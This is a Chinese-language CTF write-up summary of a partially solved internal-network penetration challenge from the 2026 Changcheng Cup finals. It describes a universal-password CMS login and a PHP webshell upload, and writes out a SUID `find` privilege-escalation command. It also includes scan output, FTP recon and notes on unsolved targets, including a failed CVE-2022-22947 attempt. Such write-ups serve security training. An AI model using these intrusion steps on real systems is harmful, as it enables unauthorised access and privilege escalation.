---
赛事: 第三届「长城杯」网数智安全大赛（防护赛）· 第十九届 CISCN 创新实践能力赛 · 总决赛
年份: 2026
阶段: 决赛
题目: ISW（内网渗透）
方向: 渗透 / 内网横向
来源: http://c1oudfl0w0.github.io/blog/2026/04/28/CCB-3rd-决赛
抓取时间: 2026-12-13
完整度: 摘要
---

# ISW（第三届长城杯总决赛 · 2026-04-28）

> 说明：本篇为**部分解**记录。作者（NISA-325Spark，第 58 名）打通了外网打点与提权，
> 内网四个目标全部卡住。原文未贴 flag。本整理只如实转录已走通的链条与各靶的侦察结果。

## 一、外网打点：192.168.7.8

目标：**华讯内容管理系统**（CMS），标题 `首页 | 华讯内容管理系统`，HTTP 80 + SSH 22。

1. **后台万能密码登录** —— admin 账号用万能密码直接进后台。
2. **后台上传 php 马 getshell** —— webshell 落地 `cmsapp:/opt/cms/uploads`。
3. **SUID 提权**：

```bash
(cmsapp:/opt/cms/uploads) $ find / -perm -u=s -type f 2>/dev/null
/usr/libexec/polkit-agent-helper-1
/usr/bin/fusermount3
/usr/bin/su
/usr/bin/chsh
/usr/bin/mount
/usr/bin/passwd
/usr/bin/pkexec
/usr/bin/sudo
/usr/bin/umount
/usr/bin/gpasswd
/usr/bin/chfn
/usr/bin/newgrp
/usr/bin/find            ← 可用
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
# （snap/core20/2717 下另有一批，同样含 /usr/bin/find）
```

利用 GTFOBins 的 `find`：

```bash
/usr/bin/find . -exec /bin/sh -pc "cat /f1ag" \; -quit
```

> 注意文件名是 `f1ag`（数字 1），不是 `flag`。

## 二、内网信息收集

双网卡：

```text
eth0: 10.11.131.243/28   (brd 10.11.131.255)
eth1: 192.168.7.8/24     (brd 192.168.7.255)
```

存活扫描：

```text
[*] start_Live_scan
 {icmp} 192.168.7.2     up
 {icmp} 192.168.7.8     up
 {icmp} 192.168.7.13    up
 {icmp} 192.168.7.51    up
 {icmp} 192.168.7.83    up
 {icmp} 192.168.7.128   up
[*] live Hosts num: 6
 192.168.7.2:   [53]
 192.168.7.8:   [22 80]
 192.168.7.13:  [22 25 110 11434]
 192.168.7.51:  [22 80 50051]
 192.168.7.83:  [21 22 8092]
 192.168.7.128: [22]
[*] WebTitle http://192.168.7.8        code:200 len:8402  title:首页 | 华讯内容管理系统
[*] WebTitle http://192.168.7.51       code:200 len:595   title:Directory listing for /
[+] InfoScan http://192.168.7.51       [目录遍历]
[*] WebTitle http://192.168.7.13:11434 code:200 len:17    title:None
[*] WebTitle http://192.168.7.83:8092  code:404 len:282   title:None
```

## 三、内网四个目标（均未解）

### 1. 192.168.7.13 —— ollama + mailserver（未解）

- 端口 `22 25 110 11434`；
- `11434` 是 **ollama 0.18.2**（版本太新，已知 CVE 不适用）；
- ollama 存在 **SSRF**；
- 作者判断下一步应打 SSRF 到邮件系统（25/110），但没打通。

### 2. 192.168.7.51 —— 目录遍历 + KMS protobuf（未解）

- 80 端口 `Directory listing for /`，存在**目录遍历**；
- 50051 端口是 KMS 服务（protobuf over TCP）。

`kms.proto`：

```proto
syntax = "proto3";

enum ActionType {
    CREATE = 0;
    READ   = 1;
    UPDATE = 2;
    DELETE = 3;
}

message Credential {
    uint32 id           = 1;
    string service_name = 2;
    uint32 key_size     = 3;
    bytes  secret_key   = 4;
}

message KmsRequest {
    ActionType action = 1;
    Credential cred   = 2;
}

message KmsResponse {
    bool       success = 1;
    string     message = 2;
    Credential cred    = 3;
}
```

`protokms` 反编译结果：

**初始化 `sub_2C80`**
1. 打开配置文件 `/etc/passwd.keys`；
2. `fscanf("%31[^:]:%255s", ...)` 读格式化密钥；
3. 字符串指针存 `qword_82C0`，长度存 `dword_8280`。

**主循环 `sub_2D50`**
1. 从 stdin 读 **2 字节**作为后续包长度；
2. `malloc` 对应大小缓冲区；
3. 调封装的 `read()`（`sub_2BF0`）确保完整读取；
4. `sub_3360`（`protobuf_c_message_unpack`）解析为 `KmsRequest`；
5. 检查 `request->action`（**偏移 24**）分发到处理函数；
6. `sub_33B0`（`protobuf_c_message_free_unpacked`）释放，进下一轮。

### 3. 192.168.7.83 —— spring gateway + ftp（未解）

- 8092 端口是 **Spring Cloud Gateway**：

```bash
Target: http://192.168.7.83:8092/
[10:42:01] 200 -  163B  - /actuator
[10:42:01] 200 -    2B  - /actuator/gateway/routes
```

```json
{"_links":{"self":{"href":"http://192.168.7.83:8092/actuator","templated":false},
"gateway":{"href":"http://192.168.7.83:8092/actuator/gateway","templated":false}}}
```

**CVE-2022-22947 不通**（`/actuator/gateway/routes` 为空数组，且 refresh 端点无响应）。

- 21 端口 **vsFTPd 3.0.5**，**匿名可登**：

```bash
ftp> passive
Passive mode on.
ftp> ls
drwxr-xr-x    1 ftp      ftp          4096 Mar 20 13:11 pub
ftp> cd pub
ftp> ls
-r--r--r--    1 ftp      ftp      38846258 Mar 10 16:14 app.jar
```

拿到 38 MB 源码 `app.jar`，关键类：

```java
@RestController
@RequestMapping({"/analyze"})
public class AnalyzerController {
    private final TokenBean tokenBean;

    @Autowired
    public AnalyzerController(TokenBean tokenBean) { this.tokenBean = tokenBean; }

    @PostMapping
    public Mono<String> analyze(@RequestHeader("X-Token") String token,
                                @RequestParam MultiValueMap<String, String> params) {
        String expectedToken = this.tokenBean.generateToken();
        if (!expectedToken.equals(token)) {
            return Mono.just("forbidden");
        }
        String serialVersionUID = (String) params.getFirst("uid");
        if (serialVersionUID == null) return Mono.just("missing id");
        String data = (String) params.getFirst("data");
        AnalyzerBean tool = new AnalyzerBean(this.tokenBean, serialVersionUID, data);
        return Mono.just(tool.readObject());
    }
}
```

> 卡点：需要**预测 `TokenBean.generateToken()` 的随机数**。作者未解。

### 4. 192.168.7.2 —— DNS（53，未进一步）

## 四、结论

| 目标 | 结果 |
|---|---|
| 192.168.7.8 外网 CMS | ✅ 万能密码 → 上传 php 马 → SUID find 提权 → `/f1ag` |
| 192.168.7.13 ollama/mail | ❌ SSRF 思路未打通 |
| 192.168.7.51 KMS | ❌ 目录遍历 + protobuf 逆向完成，利用未完成 |
| 192.168.7.83 gateway | ❌ CVE-2022-22947 不通；ftp 拿到 app.jar，卡在 token 随机数 |
| 192.168.7.2 DNS | ❌ 未深入 |

## 五、未获取

- 内网四个目标的 flag 全部未拿到，原文如实写「Unsolved」。
- 外网 `/f1ag` 的内容（flag 字面值）原文未贴。

## 参考

- <http://c1oudfl0w0.github.io/blog/2026/04/28/CCB-3rd-%E5%86%B3%E8%B5%9B>
- 附件 <https://github.com/C1oudfL0w0/CTF_Repo_2026>（`第三届"长城杯"铁人三项赛 决赛/Pentest/`）
